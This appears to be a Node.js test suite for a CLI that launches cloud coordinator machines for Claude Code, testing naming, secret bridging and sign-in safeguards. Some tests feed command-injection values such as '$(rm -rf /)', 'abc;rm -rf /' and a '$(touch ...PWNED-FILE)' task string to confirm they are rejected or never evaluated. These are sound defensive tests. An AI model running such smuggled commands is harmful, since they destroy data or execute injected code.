  const text = f.log.out.join('\n');
  assert.match(text, /Coordinator boss is running/);
  assert.match(text, /coordinator attach boss/);
  assert.ok(!spawned.some((a) => a.includes('attach')), 'no TTY: no attach exec');
});

test('cloud derives the coordinator name from <owner>-<repo>-<branch>-<hash>; the hash always rides along', async () => {
  const f = fixture();
  const repo = ghRepo();
  gitIn(repo, 'checkout', '-q', '-b', 'Feat/My_Thing');
  gitIn(repo, 'update-ref', 'refs/remotes/origin/Feat/My_Thing', 'HEAD'); // as if pushed (origin URL is fake)
  await main(['cloud'], { ...f.deps, cwd: repo });
  const tail2 = createHash('sha1').update('owner/cloudrepo@Feat/My_Thing').digest('hex').slice(0, 7);
  assert.equal(f.log.create[0].opts.metadata.name, `owner-cloudrepo-feat-my-thing-${tail2}`);

  // A slug over 40 characters is truncated with a sha1 tail of owner/repo@branch, so two different
  // repos whose slugs share the first 32 characters still cannot collide on the name.
  const longOwner = 'an-owner-with-a-very-long-name', longRepo = 'a-repository-with-an-even-longer-name', longBranch = 'branch-name-that-goes-on-and-on';
  const tail = createHash('sha1').update(`${longOwner}/${longRepo}@${longBranch}`).digest('hex').slice(0, 7);
  const g = fixture();
  const repo2 = ghRepo();
  gitIn(repo2, 'remote', 'set-url', 'origin', `https://github.com/${longOwner}/${longRepo}.git`);
  gitIn(repo2, 'checkout', '-q', '-b', longBranch);
  gitIn(repo2, 'update-ref', `refs/remotes/origin/${longBranch}`, 'HEAD');
  await main(['cloud'], { ...g.deps, cwd: repo2 });
  const long = g.log.create[0].opts.metadata.name;
  assert.equal(long, `an-owner-with-a-very-long-name-a-${tail}`);
  assert.ok(long.length <= 40, long);
  const h = fixture();
  const repo3 = ghRepo();
  gitIn(repo3, 'remote', 'set-url', 'origin', `https://github.com/${longOwner}/a-repository-with-an-even-longer-other.git`);
  gitIn(repo3, 'checkout', '-q', '-b', longBranch);
  gitIn(repo3, 'update-ref', `refs/remotes/origin/${longBranch}`, 'HEAD');
  await main(['cloud'], { ...h.deps, cwd: repo3 });
  assert.notEqual(h.log.create[0].opts.metadata.name, long, 'same truncation prefix, different repo: the hash tail differs');
});

test('cloud refuses outside a repo and on a non-github origin, and never echoes the remote URL', async () => {
  const f = fixture();
  await assert.rejects(main(['cloud'], { ...f.deps, cwd: mkdtempSync(join(tmpdir(), 'cc-norepo-')) }), /inside a git repository/);
  const repo = ghRepo();
  gitIn(repo, 'remote', 'set-url', 'origin', 'https://x:tok12345@gitlab.example.com/o/r.git');
  const e = await main(['cloud'], { ...f.deps, cwd: repo }).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /github\.com/);
  assert.doesNotMatch(e.message, /tok12345|gitlab\.example\.com/);
  assert.equal(f.log.create.length, 0);
});

test('cloud refuses local work off a terminal and names the push command; on a TTY it asks first', async () => {
  const f = fixture();
  const repo = ghRepo();
  gitIn(repo, 'commit', '-q', '--allow-empty', '-m', 'local only');
  const e = await main(['cloud'], { ...f.deps, cwd: repo }).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.equal(e.short, 'Local work is not on GitHub.');
  assert.match(e.message, /cloud clone comes from GitHub[\s\S]*git push/);
  assert.equal(f.log.create.length, 0);
  // Declining stops; agreeing starts.
  const g = fixture();
  const asked = [];
  await main(['cloud'], { ...g.deps, cwd: repo, tty: true, ask: async (q) => { asked.push(q); return 'n'; }, out: (s) => g.log.out.push(s), spawn: localSpawn([]) });
  assert.match(asked[0], /Start anyway\? \[y\/N\]/);
  assert.equal(g.log.create.length, 0);
  const h = fixture();
  await main(['cloud'], { ...h.deps, cwd: repo, tty: true, ask: async () => 'y', spawn: localSpawn([]) });
  assert.equal(h.log.create.length, 1);
  assert.match(h.log.out.join('\n'), /not have:[\s\S]*commit\(s\) on main are not pushed/);
});

test('cloud warns about uncommitted tracked edits but not untracked files', async () => {
  const repo = ghRepo();
  writeFileSync(join(repo, 'untracked.txt'), 'new');
  const clean = fixture();
  await main(['cloud'], { ...clean.deps, cwd: repo });
  assert.equal(clean.log.create.length, 1, 'an untracked file does not warn');
  const dirty = fixture();
  writeFileSync(join(repo, 'tracked.txt'), 'v1');
  gitIn(repo, 'add', 'tracked.txt');
  await assert.rejects(main(['cloud'], { ...dirty.deps, cwd: repo }), /uncommitted changes to tracked files/);
});

// A running coordinator of this installation on this repo and branch.
const own = (f, name = 'boss', extra = {}) => ({ sandboxId: 'm1', name: `coord-${name}`, state: 'running', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name, repo: 'owner/cloudrepo', branch: 'main', install: installId(f.deps.env), ...extra } });

test('cloud reattaches to a running coordinator whose repo, branch and install labels match, instead of starting', async () => {
  const f = fixture({ machines: [] });
  f.machines.push(own(f));
  const spawned = [];
  await main(['cloud', '--name', 'boss'], { ...f.deps, cwd: ghRepo(), spawn: localSpawn(spawned) });
  assert.equal(f.log.create.length, 0);
  assert.match(f.log.out.join('\n'), /Reattaching to boss/);
  assert.match(f.log.out.join('\n'), /coordinator attach boss/); // non-TTY attach prints the command

  // --json on reattach stays machine-readable; --no-attach on a TTY prints the command instead of exec'ing.
  const j = fixture();
  j.machines.push(own(j));
  await main(['cloud', '--name', 'boss', '--json'], { ...j.deps, cwd: ghRepo(), spawn: localSpawn([]) });
  const row = JSON.parse(j.log.out.join('\n'));
  assert.equal(row.reattached, true);
  assert.equal(row.name, 'boss');
  assert.equal(row.machine, 'coord-boss');
  const n = fixture();
  n.machines.push(own(n));
  const spawned2 = [];
  await main(['cloud', '--name', 'boss', '--no-attach'], { ...n.deps, cwd: ghRepo(), tty: true, spawn: localSpawn(spawned2) });
  assert.ok(!spawned2.some((a) => a.includes('attach')), '--no-attach on reattach does not exec attach');
  assert.match(n.log.out.join('\n'), /coordinator attach boss/);

  // --env on a reattach applies nowhere: the coordinator is already running, so it says so by name.
  const e = fixture();
  e.machines.push(own(e));
  const notes = [];
  const envFile = join(mkdtempSync(join(tmpdir(), 'cc-env-')), 'vars.env');
  writeFileSync(envFile, 'K=v\n');
  await main(['cloud', '--name', 'boss', '--env', envFile], { ...e.deps, cwd: ghRepo(), note: (s) => notes.push(s) });
  assert.equal(e.log.create.length, 0);
  assert.match(notes.join('\n'), /env files were not applied.*already runs/);
});

test('cloud refuses to reattach when the same name is another repo, another branch or not running', async () => {
  for (const [meta, pattern, state] of [
    [(id) => ({ purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss', repo: 'other/repo', branch: 'main', install: id }), /belongs to other\/repo, not owner\/cloudrepo/],
    [(id) => ({ purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss', repo: 'owner/cloudrepo', branch: 'dev', install: id }), /on branch dev, not main/],
    [() => ({ purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss', repo: 'owner/cloudrepo', branch: 'main', install: 'otherinstall1234' }), /belongs to a different cloudycloud installation/], // a teammate's coordinator of the same name, repo and branch
    [() => ({ purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss' }), /no installation label/], // a machine from before install labels existed cannot be verified by cloud
    [(id) => ({ purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss', repo: 'owner/cloudrepo', branch: 'main', install: id }), /it is stopped/, 'stopped'],
  ]) {
    const f = fixture();
    f.machines.push({ sandboxId: 'm1', name: 'coord-boss', state: state ?? 'running', metadata: meta(installId(f.deps.env)) });
    const e = await main(['cloud', '--name', 'boss'], { ...f.deps, cwd: ghRepo(), spawn: localSpawn([]) }).then(() => { throw new Error('started anyway'); }, (x) => x);
    assert.match(e.message, pattern, JSON.stringify(meta('x')));
    assert.match(e.message, /--name|coordinator stop boss|coordinator attach boss/);
    assert.equal(f.log.create.length, 0);
  }
});

test('cloud reattach attaches the machine it validated, not a same-named one created beside it', async () => {
  // Two coordinators named boss: a teammate's (foreign install) listed first, this installation's second.
  // A reattach that looked the name up again would hit the foreign row; the validated machine is carried through.
  const f = fixture();
  f.machines.push(
    { sandboxId: 'm_foreign', name: 'coord-boss', state: 'running', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss', repo: 'owner/cloudrepo', branch: 'main', install: 'otherinstall1234' } },
    own(f),
  );
  const spawned = [];
  await main(['cloud', '--name', 'boss'], { ...f.deps, cwd: ghRepo(), spawn: localSpawn(spawned) });
  assert.equal(f.log.create.length, 0);
  assert.match(f.log.out.join('\n'), /Reattaching to boss/);
  assert.match(f.log.out.join('\n'), /cloudycloud coordinator attach boss/);
});

test('cloud --account on a reattach checks the live lease, not the stale machine label', async () => {
  // The machine's account metadata was written at creation and cannot change; a replacement
  // sign-in moved the local lease to personal, so --account must match the lease, not the label.
  const f = fixture();
  f.machines.push(own(f, 'boss', { account: 'work' }));
  seedAccount(f, 'personal', { email: 'p@x', leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  await main(['cloud', '--name', 'boss', '--account', 'personal'], { ...f.deps, cwd: ghRepo(), spawn: localSpawn([]) });
  assert.match(f.log.out.join('\n'), /Reattaching to boss/);
  // And the stale metadata label no longer passes the guard either.
  const g = fixture();
  g.machines.push(own(g, 'boss', { account: 'work' }));
  seedAccount(g, 'personal', { email: 'p@x', leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  const e = await main(['cloud', '--name', 'boss', '--account', 'work'], { ...g.deps, cwd: ghRepo(), spawn: localSpawn([]) }).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /runs on account personal, not work/);
});

test('coordinator attach refuses a same-named coordinator of a different installation; a legacy one still attaches by name', async () => {
  const foreign = { sandboxId: 'm1', name: 'coord-boss', state: 'running', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss', install: 'otherinstall1234' } };
  const f = fixture({ machines: [foreign] });
  await assert.rejects(main(['attach', 'boss'], f.deps), /belongs to a different cloudycloud installation/);
  // Machines without an install label predate labelling: explicit `attach NAME` remains the way to reach one.
  const g = fixture({ machines: [{ sandboxId: 'm1', name: 'coord-boss', state: 'running', metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss' } }] });
  await main(['attach', 'boss'], g.deps);
  assert.equal(g.log.out[0], 'cloudycloud coordinator attach boss');
  // And one of this installation's own attaches fine.
  const h = fixture();
  h.machines.push(own(h));
  await main(['attach', 'boss'], h.deps);
  assert.equal(h.log.out[0], 'cloudycloud coordinator attach boss');
});

test('cloud --branch B counts unpushed commits on local B, not on HEAD; a missing local B skips the check', async () => {
  // main is checked out and clean; local dev has one commit origin does not. The old origin/dev..HEAD
  // compare saw 0 and let the cloud clone start without the commit.
  const repo = ghRepo();
  gitIn(repo, 'checkout', '-q', '-b', 'dev');
  gitIn(repo, 'commit', '-q', '--allow-empty', '-m', 'dev only');
  gitIn(repo, 'update-ref', 'refs/remotes/origin/dev', 'HEAD~1');
  gitIn(repo, 'checkout', '-q', 'main');
  const f = fixture();
  await assert.rejects(main(['cloud', '--branch', 'dev'], { ...f.deps, cwd: repo, spawn: localSpawn([]) }), /commit\(s\) on dev are not pushed to origin\/dev/);
  assert.equal(f.log.create.length, 0);
  // A branch that exists only on origin has nothing local to miss: the check is skipped and the clone gets it.
  const g = fixture();
  gitIn(repo, 'update-ref', 'refs/remotes/origin/ghost', 'HEAD');
  await main(['cloud', '--branch', 'ghost'], { ...g.deps, cwd: repo, spawn: localSpawn([]) });
  assert.equal(g.log.create.length, 1);
});

test('cloud --no-attach on a TTY starts without the attach exec', async () => {
  const f = fixture();
  const spawned = [];
  await main(['cloud', '--name', 'boss', '--no-attach'], { ...f.deps, cwd: ghRepo(), tty: true, ask: async () => 'y', spawn: localSpawn(spawned) });
  assert.equal(f.log.create.length, 1);
  assert.ok(!spawned.some((a) => a.includes('attach')));
  assert.match(f.log.out.join('\n'), /coordinator attach boss/);
});

test('cloud on a TTY starts and attaches through the same spawn path as coordinator attach', async () => {
  const f = fixture();
  const spawned = [];
  const status = await main(['cloud', '--name', 'boss'], { ...f.deps, cwd: ghRepo(), tty: true, ui: tty(), ask: async () => 'y', spawn: localSpawn(spawned) });
  assert.equal(f.log.create.length, 1);
  assert.equal(status, 0);
  assert.ok(spawned.some((a) => a.some((x) => /tmux.*attach.*claude/.test(x))), JSON.stringify(spawned));
});

test('cloud rejects bad flags before keys or git are used', async () => {
  const f = fixture();
  for (const args of [['cloud', '--nope'], ['cloud', '--name'], ['cloud', '--name', 'a', '--name', 'b'], ['cloud', '--env'], ['cloud', 'positional']]) {
    await assert.rejects(main(args, { ...f.deps, cwd: ghRepo(), get sdk() { throw new Error('SDK touched'); } }), /cloud/);
  }
});

// ---- --env bridging into the coordinator machine ----

const ENV_SECRET = 'envl1t_S3NTINEL-must-not-leak';

test('start --env attaches a variable by name only when its name is a stored proxy secret (no secrets set)', async () => {
  const f = fixture();
  const envFile = join(mkdtempSync(join(tmpdir(), 'cc-env-')), 'vars.env');
  writeFileSync(envFile, `MY_TOKEN=${ENV_SECRET}\n`);
  // MY_TOKEN is a name the user already stored as a proxy secret, so the bridge attaches it by name.
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS += ',MY_TOKEN';
  const notes = [];
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--env', envFile], { ...f.deps, note: (s) => notes.push(s) });
  // The bridge never writes provider secrets: no `instabox secrets set` call at all.
  assert.ok(!f.store.calls.some((c) => c.argv.includes('set')), `no secrets set call: ${JSON.stringify(f.store.calls)}`);
  const patch = f.log.fetches.find((x) => x.method === 'PATCH' && /secrets/.test(x.url) && x.body.includes('MY_TOKEN'));
  assert.ok(patch, 'the secret name is attached to the machine');
  for (const c of f.log.cmds) assert.ok(!c.includes(ENV_SECRET), `value in command: ${c}`);

  // A variable whose name is NOT a stored proxy secret is never proxied — off a terminal it is skipped.
  const g = fixture();
  const envFile2 = join(mkdtempSync(join(tmpdir(), 'cc-env-')), 'vars.env');
  writeFileSync(envFile2, `UNKNOWN_VAR=${ENV_SECRET}\n`);
  const notes2 = [];
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--env', envFile2], { ...g.deps, note: (s) => notes2.push(s) });
  assert.ok(!g.store.calls.some((c) => c.argv.includes('UNKNOWN_VAR')), 'an unknown name is never stored as a secret');
  assert.ok(!g.log.fetches.some((x) => x.method === 'PATCH' && /secrets/.test(x.url) && x.body.includes('UNKNOWN_VAR')), 'not attached either');
  assert.ok(!g.log.writes.some((x) => x.p.endsWith('env.local')), 'and not copied literally without consent');
  assert.match(notes2.join('\n'), /skipped UNKNOWN_VAR/);
});

test('start --env copies a consented literal value into env.local, sourced into the session, never on a command', async () => {
  const f = fixture();
  const envFile = join(mkdtempSync(join(tmpdir(), 'cc-env-')), 'vars.env');
  writeFileSync(envFile, `MY_LIT=${ENV_SECRET}\nMY_SKIP=x\n`);
  const notes = [], asks = [];
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--env', envFile], { ...f.deps, tty: true, ask: async (q) => { asks.push(q); return /MY_LIT/.test(q) ? 'y' : 'n'; }, note: (s) => notes.push(s) });
  assert.equal(asks.length, 2, 'each unbound variable is asked about');
  const w = f.log.writes.find((x) => x.p === '/data/home/.config/cloudy-cloud/env.local');
  assert.ok(w, 'env.local written');
  assert.match(w.d, new RegExp(`^MY_LIT='${ENV_SECRET}'$`, 'm'));
  assert.doesNotMatch(w.d, /MY_SKIP/);
  assert.ok(f.log.cmds.some((c) => /umask 077 && : > '[^']*env\.local'/.test(c)));
  assert.ok(f.log.cmds.some((c) => /chmod 600 '[^']*env\.local'/.test(c)));
  const tmux = f.log.cmds.find((c) => /tmux new-session -d -s claude/.test(c));
  assert.match(tmux, /launch\.sh/, 'the session command runs through launch.sh');
  assert.match(tmux, /set -a;[^]*?env\.local[^]*?set \+a;/, 'the session command still sources env.local');
  const cmds = f.log.cmds.filter((c) => !/umask 077/.test(c));
  for (const c of cmds) assert.ok(!c.includes(ENV_SECRET), `value in command: ${c}`);
  assert.match(notes.join('\n'), /copied literally: MY_LIT/);
  assert.match(notes.join('\n'), /skipped MY_SKIP: declined/);
  assert.ok(!notes.join('\n').includes(ENV_SECRET), 'the summary names names only');
});

test('start --env off a terminal skips unconsented variables and still reports by name', async () => {
  const f = fixture();
  const envFile = join(mkdtempSync(join(tmpdir(), 'cc-env-')), 'vars.env');
  writeFileSync(envFile, `MY_LIT=${ENV_SECRET}\n`);
  const notes = [];
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--env', envFile], { ...f.deps, note: (s) => notes.push(s) });
  assert.ok(!f.log.writes.some((x) => x.p.endsWith('env.local')));
  assert.match(notes.join('\n'), /skipped MY_LIT: needs consent; no terminal to ask/);
});

test('start reads env files from CLOUDY_CLOUD_ENV_FILES too', async () => {
  const f = fixture();
  const dir = mkdtempSync(join(tmpdir(), 'cc-env-'));
  const envFile = join(dir, 'vars.env');
  writeFileSync(envFile, `MY_TOKEN=${ENV_SECRET}\n`);
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS += ',MY_TOKEN';
  f.deps.env.CLOUDY_CLOUD_ENV_FILES = envFile;
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  const patch = f.log.fetches.find((x) => x.method === 'PATCH' && /secrets/.test(x.url) && x.body.includes('MY_TOKEN'));
  assert.ok(patch, 'a name already stored as a proxy secret is attached by name');
});

test('a missing --env file is a usage error and --env is repeatable', async () => {
  const f = fixture();
  await assert.rejects(main(['start', 'boss', '--repo', 'https://github.com/o/r', '--env', '/nonexistent/none.env'], f.deps), /Cannot read the --env file/);
  assert.equal(f.log.create.length, 0);
  const g = fixture();
  const dir = mkdtempSync(join(tmpdir(), 'cc-env-'));
  const a = join(dir, 'a.env'), b = join(dir, 'b.env');
  writeFileSync(a, 'K1=x\n');
  writeFileSync(b, 'K2=y\n');
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--env', a, '--env', b], g.deps);
  assert.equal(g.log.create.length, 1, 'repeatable --env reaches start');
});

// ---- each coordinator signs in to Claude for itself (#208) ----

const coordMachine = (f, name = 'a') => f.machines.push({ sandboxId: 'm1', name: `coord-${name}`, state: 'running', startedAt: new Date('2026-01-02T03:04:05Z'), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name, install: f.iid } });

test('launch.sh removes a copied credential once — a relaunch keeps the coordinator\'s own sign-in', () => {
  const home = mkdtempSync(join(tmpdir(), 'cc-launch-'));
  mkdirSync(join(home, '.config/cloudy-cloud'), { recursive: true });
  mkdirSync(join(home, '.claude'), { recursive: true });
  const bin = join(home, 'bin');
  mkdirSync(bin);
  // A stub claude: `auth status --json` cats a file the test controls; `auth login` logs the call and
  // whether the login-active marker exists while it runs.
  writeFileSync(join(bin, 'claude'), '#!/bin/sh\ncase "$1 $2" in\n "auth status") cat "$CLAUDE_STATUS_FILE";;\n "auth login") echo login >> "$HOME/.claude/login-calls"; [ -f "$HOME/.config/cloudy-cloud/login-active" ] && echo active >> "$HOME/.claude/active-seen";;\nesac\n');
  chmodSync(join(bin, 'claude'), 0o755);
  const script = join(home, 'launch.sh');
  writeFileSync(script, LAUNCH_SCRIPT);
  const status = join(home, 'status.json');
  const creds = join(home, '.claude/.credentials.json');
  const marker = join(home, '.config/cloudy-cloud/.credentials-removed');
  const env = () => ({ ...process.env, PATH: `${bin}:${process.env.PATH}`, HOME: home, CLAUDE_STATUS_FILE: status });
  const run = () => spawnSync('sh', [script, `echo ran >> ${join(home, 'ran')}`], { env: env(), encoding: 'utf8' });

  // First launch, not signed in: the copied credential goes, the marker lands, `claude auth login` runs, the command execs.
  writeFileSync(status, '{"loggedIn":false}');
  writeFileSync(creds, 'copied-from-image');
  assert.equal(run().status, 0);
  assert.ok(!existsSync(creds), 'the image credential was removed');
  assert.ok(existsSync(marker), 'the removal marker was made');
  assert.equal(readFileSync(join(home, '.claude/login-calls'), 'utf8'), 'login\n');
  assert.equal(readFileSync(join(home, '.claude/active-seen'), 'utf8'), 'active\n', 'login-active exists while claude auth login runs');
  assert.ok(!existsSync(join(home, '.config/cloudy-cloud/login-active')), 'login-active is removed when login returns');
  assert.equal(readFileSync(join(home, 'ran'), 'utf8'), 'ran\n', 'the session command ran');

  // Relaunch: the coordinator\'s own sign-in now lives in the credentials file — the marker protects it.
  writeFileSync(creds, 'its-own-login');
  writeFileSync(status, '{"loggedIn":true,"authMethod":"claude.ai"}');
  assert.equal(run().status, 0);
  assert.equal(readFileSync(creds, 'utf8'), 'its-own-login', 'a relaunch never deletes the coordinator\'s own sign-in');
  assert.equal(readFileSync(join(home, '.claude/login-calls'), 'utf8'), 'login\n', 'no second claude auth login when already signed in');
});

test('launch.sh: a credential environment variable is not a sign-in — CLAUDE_CONFIG_DIR creds go and login still runs', () => {
  const home = mkdtempSync(join(tmpdir(), 'cc-launch-'));
  mkdirSync(join(home, '.config/cloudy-cloud'), { recursive: true });
  mkdirSync(join(home, '.claude'), { recursive: true });
  const confdir = join(home, 'claude-config'); // CLAUDE_CONFIG_DIR points here, not ~/.claude
  mkdirSync(confdir, { recursive: true });
  const bin = join(home, 'bin');
  mkdirSync(bin);
  // A stub claude: `auth status` reports signed in ONLY while CLAUDE_CODE_OAUTH_TOKEN is set — the launcher's
  // `env -u` must strip it, so the check can never be satisfied by a token in the session environment.
  writeFileSync(join(bin, 'claude'), '#!/bin/sh\ncase "$1 $2" in\n "auth status") [ -n "$CLAUDE_CODE_OAUTH_TOKEN" ] && printf \'%s\' \'{"loggedIn":true,"authMethod":"claude.ai"}\' || printf \'%s\' \'{"loggedIn":false}\';;\n "auth login") echo login >> "$HOME/.claude/login-calls";;\nesac\n');
  chmodSync(join(bin, 'claude'), 0o755);
  const script = join(home, 'launch.sh');
  writeFileSync(script, LAUNCH_SCRIPT);
  const creds = join(confdir, '.credentials.json');
  writeFileSync(creds, 'copied-from-image');
  const r = spawnSync('sh', [script, `echo ran >> ${join(home, 'ran')}`], { env: { ...process.env, PATH: `${bin}:${process.env.PATH}`, HOME: home, CLAUDE_CONFIG_DIR: confdir, CLAUDE_CODE_OAUTH_TOKEN: 'sk-ant-oat01-notasignin' }, encoding: 'utf8' });
  assert.equal(r.status, 0, r.stderr);
  assert.ok(!existsSync(creds), 'the credential under CLAUDE_CONFIG_DIR was removed');
  assert.ok(existsSync(join(home, '.config/cloudy-cloud/.credentials-removed')), 'the removal marker was made');
  assert.equal(readFileSync(join(home, '.claude/login-calls'), 'utf8'), 'login\n', 'a token in the environment does not satisfy the sign-in check');
  assert.equal(readFileSync(join(home, 'ran'), 'utf8'), 'ran\n', 'the session command ran');
});

test('launch.sh: loggedIn true without the claude.ai auth method still signs in', () => {
  const home = mkdtempSync(join(tmpdir(), 'cc-launch-'));
  mkdirSync(join(home, '.config/cloudy-cloud'), { recursive: true });
  mkdirSync(join(home, '.claude'), { recursive: true });
  const bin = join(home, 'bin');
  mkdirSync(bin);
  writeFileSync(join(bin, 'claude'), '#!/bin/sh\ncase "$1 $2" in\n "auth status") cat "$CLAUDE_STATUS_FILE";;\n "auth login") echo login >> "$HOME/.claude/login-calls";;\nesac\n');
  chmodSync(join(bin, 'claude'), 0o755);
  const script = join(home, 'launch.sh');
  writeFileSync(script, LAUNCH_SCRIPT);
  const status = join(home, 'status.json');
  const env = () => ({ ...process.env, PATH: `${bin}:${process.env.PATH}`, HOME: home, CLAUDE_STATUS_FILE: status });
  const run = () => spawnSync('sh', [script, `echo ran >> ${join(home, 'ran')}`], { env: env(), encoding: 'utf8' });
  const calls = () => (existsSync(join(home, '.claude/login-calls')) ? readFileSync(join(home, '.claude/login-calls'), 'utf8').trim().split('\n').length : 0);
  for (const [i, body] of ['{"loggedIn":true}', '{"loggedIn":true,"authMethod":"apiKey"}', '{"loggedIn":true,"authMethod":"console"}'].entries()) {
    writeFileSync(status, body);
    assert.equal(run().status, 0, body);
    assert.equal(calls(), i + 1, `${body} still ran claude auth login`);
  }
});

test('start puts launch.sh on the machine and runs the session command through it', async () => {
  const f = fixture();
  await main(START, f.deps);
  const w = f.log.writes.find((x) => x.p === '/data/home/.config/cloudy-cloud/launch.sh');
  assert.ok(w, 'launch.sh was written to the machine');
  assert.equal(w.d, LAUNCH_SCRIPT);
  assert.ok(f.log.cmds.some((c) => /chmod 700 '[^']*launch\.sh'/.test(c)), 'launch.sh is mode 700');
  const tmux = f.log.cmds.find((c) => /tmux new-session -d -s claude/.test(c));
  assert.match(tmux, /launch\.sh/);
  assert.match(tmux, /--remote-control .*boss/);
});

test('the launch command really runs: the nested quoting passes the task file to cloudycloud verbatim', async () => {
  const f = fixture();
  // Stand up the machine's filesystem in a temp dir: /data/home becomes a local path.
  const root = mkdtempSync(join(tmpdir(), 'cc-e2e-'));
  const task = `do the thing 'with a quote' and keep $(touch ${root}/PWNED-FILE) literal`;
  await main([...START, '--task', task], f.deps);
  const tmux = f.log.cmds.find((c) => /tmux new-session/.test(c));
  const home = join(root, 'home');
  mkdirSync(join(home, '.config/cloudy-cloud'), { recursive: true });
  mkdirSync(join(home, '.claude'), { recursive: true });
  mkdirSync(join(home, 'cloudy-cloud/bin'), { recursive: true });
  const bin = join(root, 'bin');
  mkdirSync(bin);
  writeFileSync(join(home, '.config/cloudy-cloud/launch.sh'), LAUNCH_SCRIPT, { mode: 0o700 });
  writeFileSync(join(home, '.claude/.credentials.json'), 'copied-from-image');
  // The task file carries exactly what start's files.write sent: deadline line, blank line, task.
  writeFileSync(join(home, 'task.md'), f.log.writes.find((w) => w.p === '/data/home/task.md').d);
  // A stub claude: `auth status --json` cats a status file the test controls; `auth login` logs the call.
  writeFileSync(join(bin, 'claude'), '#!/bin/sh\ncase "$1 $2" in\n "auth status") cat "$CLAUDE_STATUS_FILE";;\n "auth login") echo login >> "$HOME/.claude/login-calls";;\nesac\n', { mode: 0o755 });
  // cloudy-cloud prints its argument count and each argument in <brackets>.
  writeFileSync(join(home, 'cloudy-cloud/bin/cloudy-cloud'), '#!/bin/sh\nprintf \'argc=%s\\n\' "$#"\nfor a in "$@"; do printf \'<%s>\\n\' "$a"; done\n', { mode: 0o755 });
  const status = join(root, 'status.json');
  const cmd = tmux.replaceAll('/data/home', home);
  const run = () => spawnSync('sh', ['-c', `tmux() { [ "$1" = new-session ] && eval "$7"; }; ${cmd}`], { encoding: 'utf8', env: { PATH: `${bin}:/usr/bin:/bin`, HOME: home, CLAUDE_STATUS_FILE: status } });

  // First launch, signed in: the copied credential goes once, the task file reaches cloudy-cloud as ONE argument.
  writeFileSync(status, '{"loggedIn":true,"authMethod":"claude.ai"}');
  const r1 = run();
  assert.equal(r1.status, 0, r1.stderr);
  assert.match(r1.stdout, /^argc=3$/m, r1.stdout);
  assert.match(r1.stdout, /^<--remote-control>$/m);
  assert.match(r1.stdout, /^<boss>$/m);
  assert.ok(r1.stdout.includes(`${task}>`), `the task text is the tail of the prompt argument:\n${r1.stdout}`);
  assert.ok(!existsSync(join(root, 'PWNED-FILE')), 'the task text was never evaluated');
  assert.ok(!existsSync(join(home, '.claude/.credentials.json')), 'the copied credential was removed');
  assert.ok(existsSync(join(home, '.config/cloudy-cloud/.credentials-removed')), 'the marker was made');
  assert.ok(!existsSync(join(home, '.claude/login-calls')), 'no claude auth login when already signed in');

  // Relaunch, not signed in: the marker keeps this coordinator's own sign-in, and claude auth login runs first.
  writeFileSync(status, '{"loggedIn":false}');
  writeFileSync(join(home, '.claude/.credentials.json'), 'its-own-login');
  const r2 = run();
  assert.equal(r2.status, 0, r2.stderr);
  assert.equal(readFileSync(join(home, '.claude/.credentials.json'), 'utf8'), 'its-own-login', 'a relaunch never deletes the coordinator\'s own sign-in');
  assert.equal(readFileSync(join(home, '.claude/login-calls'), 'utf8'), 'login\n', 'claude auth login ran when not signed in');
});

test('a non-TTY start waiting for sign-in exits 0 with needsLogin, the claude.ai URL only, and keeps the machine', async () => {
  const f = fixture({ pane: 'Sign in at https://claude.ai/login?state=abc123 to continue\nsee also https://example.com/x and https://claude.ai/code/session_9', auth: [NOT_YET] });
  const res = await main([...START, '--json'], f.deps);
  assert.deepEqual(f.log.killed, [], 'the machine waits for sign-in, it is not deleted');
  assert.equal(res.needsLogin, true);
  assert.equal(res.loginUrl, 'https://claude.ai/login?state=abc123');
  const j = JSON.parse(f.log.out[0]);
  assert.equal(j.started, true);
  assert.equal(j.needsLogin, true);
  assert.equal(j.loginUrl, 'https://claude.ai/login?state=abc123', 'a claude.ai sign-in URL is read back');
  assert.equal(j.next, 'cloudycloud coordinator login boss');

  // No claude sign-in URL on the pane — a /code/ Remote Control link and foreign URLs are never reported.
  const g = fixture({ pane: 'working\nsee https://example.com/login and https://claude.ai/code/session_9', auth: [NOT_YET] });
  await main([...START, '--json'], g.deps);
  const gj = JSON.parse(g.log.out[0]);
  assert.equal(gj.needsLogin, true);
  assert.equal(gj.loginUrl, undefined, 'no non-Claude or Remote Control URL is read back');
});

test('login --code rejects anything but word characters before the pane is touched', async () => {
  for (const bad of ['abc;rm -rf /', 'a b', 'a\nb', 'a&&b', '$(rm -rf /)', 'a/b', 'a"b', "a'b", 'x'.repeat(513), '']) {
    const f = fixture();
    coordMachine(f);
    await assert.rejects(main(['login', 'a', '--code', bad], f.deps), /--code takes/, JSON.stringify(bad));
    assert.ok(!f.log.cmds.some((c) => /send-keys|load-buffer/.test(c)), JSON.stringify(bad));
    assert.ok(!f.log.writes.some((w) => w.d === bad), JSON.stringify(bad));
  }
});

test('login --code is refused when the pane is not at a sign-in code prompt', async () => {
  for (const pane of ['Claude Code v2.1\n  working\n', 'Sign in at https://claude.ai/login?state=abc123 to continue\n']) {
    const f = fixture({ pane });
    coordMachine(f);
    await assert.rejects(main(['login', 'a', '--code', 'OK-code-1'], f.deps), /not waiting for a sign-in code/);
    assert.ok(!f.log.cmds.some((c) => /send-keys|load-buffer/.test(c)), `keys sent at the wrong screen: ${pane}`);
  }
});

